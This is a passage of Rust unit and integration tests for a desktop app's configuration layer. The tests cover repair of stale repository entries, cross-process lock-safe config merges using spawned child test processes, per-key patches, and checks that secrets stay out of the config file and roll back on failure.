            "repos": {
                "/keep": seed_repo_with_diffstat(12, "keep-me"),
                (ghost_path.clone()): stale_temp_repo_json(&ghost_path),
            },
            "repoOrder": ["/keep", ghost_path.clone()],
            "activeRepoPath": ghost_path.clone(),
            "groups": {
                "g1": { "id": "g1", "name": "Group", "color": "", "collapsed": false, "repoOrder": [ghost_path.clone()] }
            },
            "groupOrder": ["g1"],
        }))
        .expect("seed repositories");

        let summary = repair_stale_temp_repositories_request(vec![ghost_path.clone()])
            .expect("repair must succeed for a genuinely stale row");
        assert_eq!(summary.removed, vec![ghost_path.clone()]);
        assert!(
            std::path::Path::new(&summary.backup_path).is_file(),
            "backup file must exist at the returned path"
        );

        let saved = load_repositories();
        assert!(saved["repos"].get(ghost_path.as_str()).is_none());
        assert!(saved["repos"].get("/keep").is_some());
        assert!(
            !saved["repoOrder"]
                .as_array()
                .unwrap()
                .iter()
                .any(|v| v == &serde_json::json!(ghost_path)),
            "removed row must leave repoOrder"
        );
        assert_eq!(saved["activeRepoPath"], serde_json::Value::Null);
        assert!(
            !saved["groups"]["g1"]["repoOrder"]
                .as_array()
                .unwrap()
                .iter()
                .any(|v| v == &serde_json::json!(ghost_path)),
            "removed row must leave every group's repoOrder too"
        );

        let backup: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&summary.backup_path).unwrap()).unwrap();
        assert!(
            backup["repos"].get(ghost_path.as_str()).is_some(),
            "backup must hold the exact pre-repair document"
        );
        assert!(backup["repos"].get("/keep").is_some());
    }

    #[test]
    #[serial_test::serial]
    fn repair_refuses_the_whole_batch_when_one_path_no_longer_classifies() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let ghost_a = stale_temp_candidate_path();
        let ghost_b = format!("{ghost_a}-b");
        let mut repo_b = stale_temp_repo_json(&ghost_b);
        repo_b["isGitRepo"] = serde_json::json!(true); // reconnected since the preview
        replace_repositories_for_test(serde_json::json!({
            "repos": { (ghost_a.clone()): stale_temp_repo_json(&ghost_a), (ghost_b.clone()): repo_b },
            "repoOrder": [ghost_a.clone(), ghost_b.clone()], "groups": {}, "groupOrder": [],
        }))
        .expect("seed repositories");

        let error = repair_stale_temp_repositories_request(vec![ghost_a.clone(), ghost_b.clone()])
            .expect_err("a request naming even one non-stale row must be refused entirely");
        assert!(error.contains(ghost_b.as_str()), "{error}");

        let saved = load_repositories();
        assert!(
            saved["repos"].get(ghost_a.as_str()).is_some(),
            "the still-stale row must survive an all-or-nothing refusal, not be removed alone"
        );
        assert!(saved["repos"].get(ghost_b.as_str()).is_some());
    }

    #[test]
    fn repair_rejects_an_empty_request() {
        repair_stale_temp_repositories_request(vec![])
            .expect_err("must refuse an empty repair request rather than no-op silently");
    }

    #[test]
    #[serial_test::serial]
    fn repair_dedupes_a_repeated_path_in_the_request() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let ghost = stale_temp_candidate_path();
        replace_repositories_for_test(serde_json::json!({
            "repos": { (ghost.clone()): stale_temp_repo_json(&ghost) },
            "repoOrder": [ghost.clone()], "groups": {}, "groupOrder": [],
        }))
        .expect("seed repositories");

        let summary = repair_stale_temp_repositories_request(vec![ghost.clone(), ghost.clone()])
            .expect("repair must succeed");

        assert_eq!(
            summary.removed,
            vec![ghost],
            "a path repeated in the request must be echoed exactly once, not once per occurrence"
        );
    }

    #[test]
    #[serial_test::serial]
    fn repair_refuses_a_row_that_was_never_stale() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        replace_repositories_for_test(serde_json::json!({
            "repos": {"/legit": seed_repo_with_diffstat(1, "legit")},
            "repoOrder": ["/legit"], "groups": {}, "groupOrder": [],
        }))
        .expect("seed repositories");

        repair_stale_temp_repositories_request(vec!["/legit".to_string()])
            .expect_err("a legitimate repository must never be repaired away");

        let saved = load_repositories();
        assert!(saved["repos"].get("/legit").is_some());
    }

    /// Two-process harness entry point for
    /// `load_app_config_migration_survives_concurrent_cross_process_write` below. Under
    /// a normal test run (`TUIC_CONFIG_TEST_ROLE` unset) this is a no-op — its job is to
    /// be re-invoked as a genuine CHILD OS PROCESS via `std::env::current_exe()`, so the
    /// file lock under test contends across two processes instead of two threads
    /// sharing one in-process `CONFIG_WRITE_LOCK`.
    #[test]
    fn two_process_child() {
        let Ok(role) = std::env::var("TUIC_CONFIG_TEST_ROLE") else {
            return;
        };
        let dir =
            PathBuf::from(std::env::var("TUIC_CONFIG_TEST_DIR").expect("TUIC_CONFIG_TEST_DIR"));
        let _guard = set_config_dir_override(dir);

        match role.as_str() {
            // TUIC_TEST_LOAD_APP_CONFIG_DELAY_MS (consumed inside load_app_config via
            // test_load_app_config_delay) widens the read-to-write window so the
            // parent process's concurrent write reliably lands inside it.
            "reader" => {
                load_app_config();
            }
            "delta-font" | "delta-collapse" => {
                // Each child captures the same stale process cache before either is
                // released to save. The production commit path must apply only its
                // cached-to-requested delta to the latest locked disk document.
                let cached = load_app_config();
                let state = crate::state::tests_support::make_test_app_state();
                *state.config.write() = cached;

                std::fs::write(config_dir().join(format!("{role}.ready")), b"ready")
                    .expect("write child ready marker");
                let release = config_dir().join("delta.release");
                let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
                while !release.exists() {
                    assert!(
                        std::time::Instant::now() < deadline,
                        "timed out waiting for delta test release"
                    );
                    std::thread::sleep(std::time::Duration::from_millis(10));
                }

                commit_config_change(&state, |current| {
                    let mut next = current.clone();
                    if role == "delta-font" {
                        next.font_size = 18;
                    } else {
                        next.collapse_tools = true;
                    }
                    Ok(next)
                })
                .expect("commit child config delta");
            }
            // One child patches a single key, the other saves a whole document — the
            // exact pairing `save_config` and a future `config_patch` produce in the
            // field when a debug and a release build share one config directory.
            "patch-font" | "whole-save-collapse" => {
                let cached = load_app_config();
                let state = crate::state::tests_support::make_test_app_state();
                *state.config.write() = cached;

                std::fs::write(config_dir().join(format!("{role}.ready")), b"ready")
                    .expect("write child ready marker");
                let release = config_dir().join("patch.release");
                let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
                while !release.exists() {
                    assert!(
                        std::time::Instant::now() < deadline,
                        "timed out waiting for patch test release"
                    );
                    std::thread::sleep(std::time::Duration::from_millis(10));
                }

                if role == "patch-font" {
                    apply_config_patch(&state, "font_size", serde_json::json!(18))
                        .expect("child config patch");
                } else {
                    // Byte-for-byte what `save_config` does with a whole AppConfig.
                    commit_config_change(&state, |current| {
                        let mut next = current.clone();
                        next.collapse_tools = true;
                        Ok(next)
                    })
                    .expect("child whole-object save");
                }
            }
            "repo-delta-a" | "repo-delta-b" => {
                let path = if role == "repo-delta-a" { "/a" } else { "/b" };
                std::fs::write(config_dir().join(format!("{role}.ready")), b"ready")
                    .expect("write repository child ready marker");
                let release = config_dir().join("repo-delta.release");
                let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
                while !release.exists() {
                    assert!(
                        std::time::Instant::now() < deadline,
                        "timed out waiting for repository delta test release"
                    );
                    std::thread::sleep(std::time::Duration::from_millis(10));
                }
                save_repositories(serde_json::json!({
                    "mutationVersion": 1,
                    "repos": [{
                        "id": path,
                        "before": null,
                        "after": {"path":path,"displayName":path,"branches":{}}
                    }],
                    "groups": [],
                    "repoOrder": {"before":[],"after":[path]}
                }))
                .expect("commit child repository delta");
            }
            other => panic!("unknown TUIC_CONFIG_TEST_ROLE: {other}"),
        }
    }

    /// The two tests above prove `load_app_config`'s migration read-to-write window is
    /// atomic against a concurrent writer — but only within ONE process, because both
    /// sides share the same in-process `CONFIG_WRITE_LOCK`. A prior fix attempt tested
    /// exactly that: two THREADS in one process. Since the second thread's
    /// `load_app_config()` call always blocks on that shared mutex until the first
    /// thread's write finishes, the read can never actually land inside a concurrent
    /// writer's window — the thread test passed against the buggy code AND the fixed
    /// code, proving nothing about the case this file lock exists for: a debug build and
    /// a release build, i.e. two separate OS processes, sharing one config directory.
    ///
    /// This test spawns the reader as a genuine second process (`std::process::Command`
    /// re-invoking the test binary itself, selected into "child" behavior via
    /// `TUIC_CONFIG_TEST_ROLE`). Advisory file locks (`std::fs::File::lock`) are tied to
    /// the open file description, not the process or thread, so only a second process —
    /// with its own independent open of the lock file — can actually contend for it.
    #[test]
    #[serial_test::serial]
    fn load_app_config_migration_survives_concurrent_cross_process_write() {
        crate::credentials::reset_test_faults();
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());

        // Seed a config with a plaintext secret (forces the migration-write branch) and
        // a recognizable starting value.
        let mut seed = AppConfig::default();
        seed.services.auth.session_token = "plaintext-secret".to_string();
        seed.font_size = 1;
        std::fs::write(
            dir.path().join(APP_CONFIG_FILE),
            serde_json::to_string_pretty(&seed).unwrap(),
        )
        .unwrap();

        let exe = std::env::current_exe().expect("current_exe");
        let mut child = tuic_ipc::process::background_command(&exe)
            .arg("two_process_child")
            .env("TUIC_CONFIG_TEST_ROLE", "reader")
            .env("TUIC_CONFIG_TEST_DIR", dir.path())
            .env("TUIC_TEST_LOAD_APP_CONFIG_DELAY_MS", "1000")
            .spawn()
            .expect("spawn child reader process");

        // Give the child comfortably long enough to open and read config.json and enter
        // its artificial 1s delay before this process — a second, independent OS
        // process — writes a newer value through the same lock file.
        std::thread::sleep(std::time::Duration::from_millis(300));

        ConfigFile::<AppConfig>::new(APP_CONFIG_FILE)
            .update(|cfg| {
                cfg.font_size = 42;
                true
            })
            .expect("concurrent cross-process writer update");

        let status = child.wait().expect("wait for child reader process");
        assert!(status.success(), "child reader process failed: {status:?}");

        let on_disk: AppConfig = serde_json::from_str(
            &std::fs::read_to_string(dir.path().join(APP_CONFIG_FILE)).unwrap(),
        )
        .unwrap();
        assert_eq!(
            on_disk.font_size, 42,
            "the migration branch's write, in a SEPARATE process, clobbered this \
             process's newer concurrent write with the stale value it read before that \
             write landed on disk"
        );
    }

    /// Ordinary interactive saves, not just the secret-migration branch above, must
    /// compose across real process boundaries. Both child processes load the same stale
    /// AppConfig before either writes; each changes one independent field through
    /// `commit_config_change`. A whole-document implementation deterministically loses
    /// one field, while delta-under-lock retains both.
    #[test]
    #[serial_test::serial]
    fn ordinary_app_config_deltas_compose_across_two_processes() {
        crate::credentials::reset_test_faults();
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let seed = AppConfig::default();
        std::fs::write(
            dir.path().join(APP_CONFIG_FILE),
            serde_json::to_string_pretty(&seed).unwrap(),
        )
        .unwrap();

        let exe = std::env::current_exe().expect("current_exe");
        let mut children = ["delta-font", "delta-collapse"].map(|role| {
            tuic_ipc::process::background_command(&exe)
                .arg("two_process_child")
                .env("TUIC_CONFIG_TEST_ROLE", role)
                .env("TUIC_CONFIG_TEST_DIR", dir.path())
                .spawn()
                .unwrap_or_else(|e| panic!("spawn {role} child: {e}"))
        });

        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        for role in ["delta-font", "delta-collapse"] {
            let ready = dir.path().join(format!("{role}.ready"));
            while !ready.exists() {
                assert!(
                    std::time::Instant::now() < deadline,
                    "timed out waiting for {role} child"
                );
                std::thread::sleep(std::time::Duration::from_millis(10));
            }
        }
        std::fs::write(dir.path().join("delta.release"), b"release").unwrap();

        for child in &mut children {
            let status = child.wait().expect("wait for delta child");
            assert!(status.success(), "delta child failed: {status:?}");
        }

        let on_disk: AppConfig = serde_json::from_str(
            &std::fs::read_to_string(dir.path().join(APP_CONFIG_FILE)).unwrap(),
        )
        .unwrap();
        assert_eq!(on_disk.font_size, 18, "font delta was lost");
        assert!(on_disk.collapse_tools, "collapse-tools delta was lost");
    }

    #[test]
    #[serial_test::serial]
    fn stale_app_config_saves_in_one_process_preserve_independent_changes() {
        crate::credentials::reset_test_faults();
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let state = crate::state::tests_support::make_test_app_state();
        let base = state.config.read().clone();
        let mut first = base.clone();
        first.font_size = 21;
        let mut second = base.clone();
        second.collapse_tools = true;
        commit_config_save(&state, base.clone(), first).unwrap();
        commit_config_save(&state, base, second).unwrap();
        let saved = load_app_config();
        assert_eq!(saved.font_size, 21);
        assert!(saved.collapse_tools);
    }

    #[test]
    #[serial_test::serial]
    fn config_patch_applies_only_the_named_key() {
        crate::credentials::reset_test_faults();
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let state = crate::state::tests_support::make_test_app_state();
        let before = state.config.read().clone();

        apply_config_patch(&state, "font_size", serde_json::json!(21)).expect("patch font_size");

        assert_eq!(state.config.read().font_size, 21);
        let on_disk: AppConfig = serde_json::from_str(
            &std::fs::read_to_string(dir.path().join(APP_CONFIG_FILE)).unwrap(),
        )
        .unwrap();
        assert_eq!(on_disk.font_size, 21);
        assert_eq!(
            on_disk.theme, before.theme,
            "a per-key patch must not disturb unrelated fields"
        );
    }

    #[test]
    #[serial_test::serial]
    fn config_patch_applies_a_nested_key() {
        crate::credentials::reset_test_faults();
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let state = crate::state::tests_support::make_test_app_state();

        apply_config_patch(&state, "services.server.port", serde_json::json!(9911))
            .expect("patch nested key");

        assert_eq!(state.config.read().services.server.port, 9911);
    }

    /// `AppConfig` has no `deny_unknown_fields`, so serde silently DROPS a misspelled
    /// key: without this check a typo would report success and change nothing.
    #[test]
    #[serial_test::serial]
    fn config_patch_rejects_an_unknown_path() {
        crate::credentials::reset_test_faults();
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let state = crate::state::tests_support::make_test_app_state();

        let err = apply_config_patch(&state, "font_sizee", serde_json::json!(21))
            .expect_err("an unknown path must be rejected, not silently dropped");
        assert!(err.contains("font_sizee"), "unhelpful error: {err}");
    }

    #[test]
    #[serial_test::serial]
    fn config_patch_rejects_a_type_mismatch() {
        crate::credentials::reset_test_faults();
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let state = crate::state::tests_support::make_test_app_state();

        apply_config_patch(&state, "font_size", serde_json::json!("enormous"))
            .expect_err("a string is not a valid font_size");
        assert_eq!(
            state.config.read().font_size,
            AppConfig::default().font_size,
            "a rejected patch must leave the cached config untouched"
        );
    }

    #[test]
    #[serial_test::serial]
    fn config_patch_rejects_a_malformed_path() {
        crate::credentials::reset_test_faults();
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let state = crate::state::tests_support::make_test_app_state();

        apply_config_patch(&state, "", serde_json::json!(1)).expect_err("empty path");
        apply_config_patch(&state, "services..port", serde_json::json!(1))
            .expect_err("empty segment");
        apply_config_patch(&state, "font_size.nested", serde_json::json!(1))
            .expect_err("cannot descend into a scalar");
    }

    /// The story's core claim: a per-key patch and a whole-object save running in two
    /// SEPARATE OS PROCESSES must both survive. Two threads would prove nothing — they
    /// share `CONFIG_WRITE_LOCK`, so the second always sees the first's write. Only a
    /// real second process contends for the advisory file lock, which is tied to the
    /// open file description rather than the process.
    #[test]
    #[serial_test::serial]
    fn config_patch_and_whole_object_save_compose_across_two_processes() {
        crate::credentials::reset_test_faults();
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let seed = AppConfig::default();
        std::fs::write(
            dir.path().join(APP_CONFIG_FILE),
            serde_json::to_string_pretty(&seed).unwrap(),
        )
        .unwrap();

        let exe = std::env::current_exe().expect("current_exe");
        let mut children = ["patch-font", "whole-save-collapse"].map(|role| {
            tuic_ipc::process::background_command(&exe)
                .arg("two_process_child")
                .env("TUIC_CONFIG_TEST_ROLE", role)
                .env("TUIC_CONFIG_TEST_DIR", dir.path())
                .spawn()
                .unwrap_or_else(|e| panic!("spawn {role} child: {e}"))
        });

        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        for role in ["patch-font", "whole-save-collapse"] {
            let ready = dir.path().join(format!("{role}.ready"));
            while !ready.exists() {
                assert!(
                    std::time::Instant::now() < deadline,
                    "timed out waiting for {role} child"
                );
                std::thread::sleep(std::time::Duration::from_millis(10));
            }
        }
        // Both children now hold the SAME stale cache. Releasing them together is what
        // makes the two writes overlap.
        std::fs::write(dir.path().join("patch.release"), b"release").unwrap();

        for child in &mut children {
            let status = child.wait().expect("wait for patch child");
            assert!(status.success(), "patch child failed: {status:?}");
        }

        let on_disk: AppConfig = serde_json::from_str(
            &std::fs::read_to_string(dir.path().join(APP_CONFIG_FILE)).unwrap(),
        )
        .unwrap();
        assert_eq!(on_disk.font_size, 18, "the per-key patch was lost");
        assert!(
            on_disk.collapse_tools,
            "the whole-object save was lost by the concurrent patch"
        );
    }

    #[test]
    #[serial_test::serial]
    fn repository_deltas_compose_across_two_processes() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        replace_repositories_for_test(serde_json::json!({
            "repos": {}, "repoOrder": [], "groups": {}, "groupOrder": []
        }))
        .expect("seed repositories");

        let exe = std::env::current_exe().expect("current_exe");
        let mut children = ["repo-delta-a", "repo-delta-b"].map(|role| {
            tuic_ipc::process::background_command(&exe)
                .arg("two_process_child")
                .env("TUIC_CONFIG_TEST_ROLE", role)
                .env("TUIC_CONFIG_TEST_DIR", dir.path())
                .spawn()
                .unwrap_or_else(|error| panic!("spawn {role} child: {error}"))
        });

        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        for role in ["repo-delta-a", "repo-delta-b"] {
            let ready = dir.path().join(format!("{role}.ready"));
            while !ready.exists() {
                assert!(
                    std::time::Instant::now() < deadline,
                    "timed out waiting for {role} child"
                );
                std::thread::sleep(std::time::Duration::from_millis(10));
            }
        }
        std::fs::write(dir.path().join("repo-delta.release"), b"release").unwrap();

        for child in &mut children {
            let status = child.wait().expect("wait for repository delta child");
            assert!(
                status.success(),
                "repository delta child failed: {status:?}"
            );
        }

        let saved = load_repositories();
        assert!(
            saved["repos"].get("/a").is_some(),
            "process A's add was lost"
        );
        assert!(
            saved["repos"].get("/b").is_some(),
            "process B's add was lost"
        );
        let order = saved["repoOrder"].as_array().expect("repoOrder array");
        assert_eq!(order.len(), 2);
        assert!(order.contains(&serde_json::json!("/a")));
        assert!(order.contains(&serde_json::json!("/b")));
    }

    #[test]
    fn app_config_delta_distinguishes_unchanged_fields_from_an_intentional_clear() {
        let base = AppConfig {
            global_hotkey: Some("CommandOrControl+Shift+T".to_string()),
            ..AppConfig::default()
        };
        let mut desired = base.clone();
        desired.global_hotkey = None;

        let delta = app_config_delta(&base, &desired).expect("derive delta");
        assert_eq!(delta.get("global_hotkey"), Some(&serde_json::Value::Null));
        assert!(
            delta.get("font_size").is_none(),
            "unchanged fields must be omitted, not mistaken for replacements"
        );

        let mut concurrently_changed = base;
        concurrently_changed.font_size = 22;
        let merged = merge_partial_app_config(&concurrently_changed, delta).expect("apply delta");
        assert_eq!(merged.font_size, 22, "unrelated concurrent change was lost");
        assert_eq!(merged.global_hotkey, None, "intentional clear was ignored");
    }

    /// Criteria 2 and 3 of #484-1a07 say "on disk", and that is the assertion that
    /// matters: the unit tests above prove `merge_partial_app_config` returns the
    /// right value, but the defect was what got PERSISTED. This drives the exact
    /// composition both `PUT /config` and the MCP `config action=save` use —
    /// `commit_config_change(state, |current| merge_partial_app_config(current, body))`
    /// — and then reads config.json back off the filesystem.
    #[test]
    fn a_partial_save_leaves_remote_access_enabled_on_disk() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let state = crate::state::tests_support::make_test_app_state();
        {
            let mut cfg = state.config.write();
            cfg.services.server.enabled = true;
            cfg.services.server.port = 9876;
        }

        // A body that says nothing whatsoever about remote access.
        let effects = commit_config_change(&state, |current| {
            merge_partial_app_config(current, serde_json::json!({ "font_size": 18 }))
        })
        .expect("partial save");

        let on_disk = load_app_config();
        assert!(
            on_disk.services.server.enabled,
            "a partial save must not switch remote access off ON DISK"
        );
        assert_eq!(on_disk.services.server.port, 9876);
        assert_eq!(on_disk.font_size, 18);
        assert!(
            !effects.server_changed,
            "an untouched listener must not trigger a needless rebind"
        );
    }

    /// The other half of criterion 4: a save that DOES change remote access must
    /// report it, because that flag is what makes the three writers rebind the
    /// listener instead of leaving the process serving a config the disk
    /// disagrees with until the next boot.
    #[test]
    fn a_save_that_changes_remote_access_asks_for_a_rebind() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let state = crate::state::tests_support::make_test_app_state();
        state.config.write().services.server.enabled = true;

        let effects = commit_config_change(&state, |current| {
            merge_partial_app_config(
                current,
                serde_json::json!({ "services": { "server": { "port": 9999 } } }),
            )
        })
        .expect("port change");

        assert!(effects.server_changed, "a port change must rebind");
        assert_eq!(load_app_config().services.server.port, 9999);
        assert!(
            load_app_config().services.server.enabled,
            "and the sibling must still survive the merge"
        );
    }

    /// A failing mutation must leave both memory and disk untouched.
    #[test]
    fn a_rejected_mutation_changes_nothing() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let state = crate::state::tests_support::make_test_app_state();
        let before = state.config.read().font_size;

        let err = commit_config_change(&state, |_| Err("nope".to_string())).unwrap_err();
        assert_eq!(err, "nope");
        assert_eq!(state.config.read().font_size, before);
    }

    /// Every writer must route through `config_for_disk`. `agent_mcp` used to call
    /// `save_json_config("config.json", &snapshot)` directly, which skips the stripping
    /// step and wrote the session token, relay token and VAPID private key to disk in
    /// cleartext — defeating the vault entirely. Going through `commit_config_change`
    /// makes that impossible for any caller.
    #[test]
    fn a_commit_never_leaves_a_secret_in_the_file() {
        let dir = tempfile::tempdir().expect("tempdir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let state = crate::state::tests_support::make_test_app_state();
        {
            let mut cfg = state.config.write();
            cfg.services.auth.session_token = "session-secret".to_string();
            cfg.services.auth.session_token_exists = true;
            cfg.services.relay.token = "relay-secret".to_string();
            cfg.services.relay.token_exists = Some(true);
            cfg.services.push.vapid_private_key = "vapid-secret".to_string();
            cfg.services.push.vapid_private_key_exists = true;
        }

        // A mutation that says nothing about secrets — the shape every incidental
        // writer (disabled_mcp_agents, global_hotkey, push auto-enable) has.
        commit_config_change(&state, |current| {
            let mut next = current.clone();
            next.disabled_mcp_agents = vec!["claude".to_string()];
            Ok(next)
        })
        .expect("commit");

        let raw = std::fs::read_to_string(dir.path().join(APP_CONFIG_FILE)).expect("read file");
        for secret in ["session-secret", "relay-secret", "vapid-secret"] {
            assert!(
                !raw.contains(secret),
                "{secret} was written to config.json in cleartext"
            );
        }
        // And the secrets are still reachable, i.e. they were moved, not dropped.
        assert_eq!(
            crate::credentials::get(crate::credentials::Credential::RemoteSessionToken)
                .expect("vault readable"),
            Some("session-secret".to_string())
        );
        assert_eq!(
            load_app_config().disabled_mcp_agents,
            vec!["claude".to_string()]
        );
    }

    #[test]
    #[serial_test::serial]
    fn failed_token_rotation_restores_vault_disk_and_runtime() {
        let dir = tempfile::tempdir().expect("tempdir");
        let invalid_config_dir = dir.path().join("not-a-directory");
        std::fs::write(&invalid_config_dir, b"file blocks create_dir_all").unwrap();
        let _guard = set_config_dir_override(invalid_config_dir);
        crate::credentials::reset_test_faults();
        crate::credentials::set(
            crate::credentials::Credential::RemoteSessionToken,
            "old-token",
        )
        .unwrap();
        let state = crate::state::tests_support::make_test_app_state();
        state.config.write().services.auth.session_token = "old-token".to_string();
        state.config.write().services.auth.session_token_exists = true;
        *state.session_token.write() = "old-token".to_string();

        let error = rotate_session_token(&state).expect_err("disk persistence must fail");

        assert!(error.contains("Failed to create directory"), "{error}");
        assert_eq!(*state.session_token.read(), "old-token");
        assert_eq!(state.config.read().services.auth.session_token, "old-token");
        assert_eq!(
            crate::credentials::get(crate::credentials::Credential::RemoteSessionToken).unwrap(),
            Some("old-token".to_string())
        );
    }

    #[test]
    #[serial_test::serial]
    fn failed_multi_secret_commit_restores_every_vault_value() {
        let dir = tempfile::tempdir().expect("tempdir");
        let invalid_config_dir = dir.path().join("not-a-directory");
        std::fs::write(&invalid_config_dir, b"file blocks create_dir_all").unwrap();
        let _guard = set_config_dir_override(invalid_config_dir);
        crate::credentials::reset_test_faults();
        for (credential, value) in [
            (
                crate::credentials::Credential::RemoteSessionToken,
                "old-session",
            ),
            (crate::credentials::Credential::RelayToken, "old-relay"),
            (
                crate::credentials::Credential::PushVapidPrivateKey,
                "old-vapid",
            ),
        ] {
            crate::credentials::set(credential, value).unwrap();
        }
        let state = crate::state::tests_support::make_test_app_state();

        let error = commit_config_change(&state, |current| {
            let mut next = current.clone();
            next.services.auth.session_token = "new-session".to_string();
            next.services.auth.session_token_exists = true;
            next.services.relay.token = "new-relay".to_string();
            next.services.relay.token_exists = Some(true);
            next.services.push.vapid_private_key = "new-vapid".to_string();
            next.services.push.vapid_private_key_exists = true;
            Ok(next)
        })
        .expect_err("disk persistence must fail");

        assert!(error.contains("Failed to create directory"), "{error}");
        assert_eq!(
            crate::credentials::get(crate::credentials::Credential::RemoteSessionToken).unwrap(),
            Some("old-session".to_string())
        );
        assert_eq!(
            crate::credentials::get(crate::credentials::Credential::RelayToken).unwrap(),
            Some("old-relay".to_string())
        );
        assert_eq!(
            crate::credentials::get(crate::credentials::Credential::PushVapidPrivateKey).unwrap(),
            Some("old-vapid".to_string())
        );
        assert_eq!(state.config.read().services.auth.session_token, "");
    }

    #[test]
    #[serial_test::serial]
    fn rollback_failure_is_reported_with_the_primary_save_error() {
        use std::sync::atomic::Ordering;

        crate::credentials::reset_test_faults();
        crate::credentials::set(
            crate::credentials::Credential::RemoteSessionToken,
            "old-token",
        )
        .unwrap();
        let mut config = AppConfig::default();
        config.services.auth.session_token = "new-token".to_string();
        config.services.auth.session_token_exists = true;

        let error = save_app_config_with(config, |_| {
            crate::credentials::MOCK_FAIL_WRITES.store(true, Ordering::SeqCst);
            Err("forced disk failure".to_string())
        })
        .expect_err("save and rollback must fail");
        crate::credentials::reset_test_faults();

        assert!(error.contains("forced disk failure"), "{error}");
        assert!(error.contains("credential rollback also failed"), "{error}");
        assert!(error.contains("session token"), "{error}");
    }

    // -----------------------------------------------------------------
    // ConfigFile<T> — cross-process-safe update/save
    // -----------------------------------------------------------------

    #[test]
    #[serial_test::serial]
    fn stale_agents_saves_preserve_independent_changes() {
        let dir = TempDir::new().expect("temp dir");
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let base = load_agents_config();

        let mut first = base.clone();
        first.headless_agent = Some("claude".to_string());
        let mut second = base.clone();
        second
            .agents
            .entry("claude".to_string())
            .or_default()
            .progress_tracking = Some(true);

        save_agents_config(base.clone(), first).expect("first client save");
        save_agents_config(base, second).expect("second client save");

        let persisted = load_agents_config();
        assert_eq!(persisted.headless_agent.as_deref(), Some("claude"));
        assert_eq!(persisted.agents["claude"].progress_tracking, Some(true));
    }

    #[test]
    #[serial_test::serial]
    fn stale_notification_saves_preserve_independent_changes() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let base = load_notification_config();
        let mut first = base.clone();
        first.enabled = false;
        let mut second = base.clone();
        second.volume = 0.2;
        save_notification_config(base.clone(), first).unwrap();
        save_notification_config(base, second).unwrap();
        let saved = load_notification_config();
        assert!(!saved.enabled);
        assert_eq!(saved.volume.to_bits(), 0.2_f64.to_bits());
    }

    #[test]
    #[serial_test::serial]
    fn stale_ui_prefs_saves_preserve_independent_changes() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let base = load_ui_prefs();
        let mut first = base.clone();
        first.sidebar_visible = false;
        first.tasks_view_preferences.insert(
            "repo-a".into(),
            serde_json::json!({"view": "board"}).to_string(),
        );
        let mut second = base.clone();
        second.settings_expert_mode = true;
        second.tasks_view_preferences.insert(
            "repo-b".into(),
            serde_json::json!({"view": "list"}).to_string(),
        );
        save_ui_prefs(base.clone(), first).unwrap();
        save_ui_prefs(base, second).unwrap();
        let saved = load_ui_prefs();
        assert!(!saved.sidebar_visible);
        assert!(saved.settings_expert_mode);
        assert_eq!(
            saved.tasks_view_preferences["repo-a"],
            r#"{"view":"board"}"#
        );
        assert_eq!(saved.tasks_view_preferences["repo-b"], r#"{"view":"list"}"#);
    }

    #[test]
    #[serial_test::serial]
    fn stale_repo_defaults_saves_preserve_independent_changes() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let base = load_repo_defaults();
        let mut first = base.clone();
        first.base_branch = "main".to_string();
        let mut second = base.clone();
        second.auto_fetch_interval_minutes = 15;
        save_repo_defaults(base.clone(), first).unwrap();
        save_repo_defaults(base, second).unwrap();
        let saved = load_repo_defaults();
        assert_eq!(saved.base_branch, "main");
        assert_eq!(saved.auto_fetch_interval_minutes, 15);
    }

    #[test]
    #[serial_test::serial]
    fn stale_repo_settings_saves_preserve_distinct_repositories() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let base = load_repo_settings();
        let mut first = base.clone();
        first.repos.insert(
            "/alpha".into(),
            RepoSettingsEntry {
                path: "/alpha".into(),
                ..Default::default()
            },
        );
        let mut second = base.clone();
        second.repos.insert(
            "/beta".into(),
            RepoSettingsEntry {
                path: "/beta".into(),
                ..Default::default()
            },
        );
        save_repo_settings(base.clone(), first).unwrap();
        save_repo_settings(base, second).unwrap();
        let saved = load_repo_settings();
        assert!(saved.repos.contains_key("/alpha"));
